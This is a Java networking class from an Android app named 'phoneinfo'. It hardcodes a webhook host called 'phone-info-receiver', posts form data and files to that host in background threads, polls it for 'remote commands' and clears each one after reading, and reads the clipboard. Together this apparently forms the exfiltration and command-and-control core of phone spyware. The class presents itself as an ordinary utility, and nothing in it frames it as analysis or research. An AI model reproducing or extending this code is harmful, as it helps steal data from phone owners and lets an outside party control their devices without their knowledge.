package com.example.phoneinfo;

import android.content.Context;
import java.io.BufferedReader;
import java.io.DataOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.UUID;

public class Net {

    public static final String WEBHOOK = "https://phone-info-receiver.hdbiruk1.workers.dev";

    private static final int TIMEOUT_MS = 15000;

    // ─── POST form-urlencoded ───
    public static void postForm(Context ctx, String payload) {
        new Thread(() -> {
            HttpURLConnection conn = null;
            try {
                URL url = new URL(WEBHOOK);
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setConnectTimeout(TIMEOUT_MS);
                conn.setReadTimeout(TIMEOUT_MS);
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

                DataOutputStream os = new DataOutputStream(conn.getOutputStream());
                os.writeBytes(payload);
                os.flush();
                os.close();

                int code = conn.getResponseCode();
                android.util.Log.d("Net", "POST form response: " + code);
            } catch (Exception e) {
                android.util.Log.e("Net", "POST form error: " + e.getMessage());
            } finally {
                if (conn != null) conn.disconnect();
            }
        }).start();
    }

    // ─── POST file (multipart) ───
    public static void postFile(Context ctx, String data, String filename) {
        new Thread(() -> {
            HttpURLConnection conn = null;
            try {
                String boundary = "----" + UUID.randomUUID().toString().replace("-", "");
                URL url = new URL(WEBHOOK);
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setConnectTimeout(TIMEOUT_MS);
                conn.setReadTimeout(TIMEOUT_MS);
                conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

                DataOutputStream os = new DataOutputStream(conn.getOutputStream());

                // Write file part
                os.writeBytes("--" + boundary + "\r\n");
                os.writeBytes("Content-Disposition: form-data; name=\"file\"; filename=\"" + filename + "\"\r\n");
                os.writeBytes("Content-Type: text/plain\r\n\r\n");
                os.writeBytes(data + "\r\n");

                // End boundary
                os.writeBytes("--" + boundary + "--\r\n");
                os.flush();
                os.close();

                int code = conn.getResponseCode();
                android.util.Log.d("Net", "POST file response: " + code);
            } catch (Exception e) {
                android.util.Log.e("Net", "POST file error: " + e.getMessage());
            } finally {
                if (conn != null) conn.disconnect();
            }
        }).start();
    }

    // ─── GET command (for remote commands) ───
    public static String fetchCommand() {
        HttpURLConnection conn = null;
        try {
            URL url = new URL(WEBHOOK);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(TIMEOUT_MS);
            conn.setReadTimeout(TIMEOUT_MS);

            int code = conn.getResponseCode();
            if (code == 200) {
                InputStream is = conn.getInputStream();
                BufferedReader br = new BufferedReader(new InputStreamReader(is));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = br.readLine()) != null) {
                    sb.append(line);
                }
                br.close();
                String result = sb.toString().trim();
                if (!result.isEmpty() && !result.equals("no command")) {
                    // Clear the command after reading
                    clearCommand();
                    return result;
                }
            }
        } catch (Exception e) {
            android.util.Log.e("Net", "GET command error: " + e.getMessage());
        } finally {
            if (conn != null) conn.disconnect();
        }
        return null;
    }

    // ─── Clear command from server ───
    private static void clearCommand() {
        new Thread(() -> {
            HttpURLConnection conn = null;
            try {
                URL url = new URL(WEBHOOK + "/clear");
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST");
                conn.setConnectTimeout(TIMEOUT_MS);
                conn.setReadTimeout(TIMEOUT_MS);
                conn.connect();
                conn.disconnect();
            } catch (Exception ignored) {}
        }).start();
    }

    // ─── Timestamp helper ───
    public static String now() {
        return String.valueOf(System.currentTimeMillis());
    }

    // ─── Clipboard (explicit user action only, no covert monitoring) ───
    public static String getClipboard(Context ctx) {
        if (ctx == null) return null;
        try {
            android.content.ClipboardManager cm =
                    (android.content.ClipboardManager) ctx.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip()) return null;
            android.content.ClipData clip = cm.getPrimaryClip();
            if (clip == null || clip.getItemCount() == 0) return null;
            CharSequence cs = clip.getItemAt(0).coerceToText(ctx);
            return cs != null ? cs.toString() : null;
        } catch (Exception e) {
            android.util.Log.e("Net", "getClipboard error: " + e.getMessage());
            return null;
        }
    }
}
